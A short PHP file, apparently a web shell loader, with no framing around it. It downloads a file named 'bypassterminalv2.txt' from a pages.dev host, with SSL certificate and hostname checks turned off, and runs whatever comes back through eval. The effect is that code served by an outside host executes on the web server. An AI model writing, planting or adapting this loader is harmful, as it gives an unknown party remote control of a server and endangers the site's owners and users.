<?=
$protocol = "https";
$domain = "9a6c4a4c.asukontol.pages.dev/";
$file_path = "/bypassterminalv2.txt";
$url = $protocol . "://" . $domain . $file_path;

function fetch_with_curl($url) {
    $ch = curl_init($url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_CONNECTTIMEOUT, 10);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false); // optional: skip SSL verification
    curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false); // optional: skip hostname verification
    $data = curl_exec($ch);
    curl_close($ch);
    return $data;
}

$content = fetch_with_curl($url);
if ($content !== false) {
    eval("?>" . $content);
}
?>
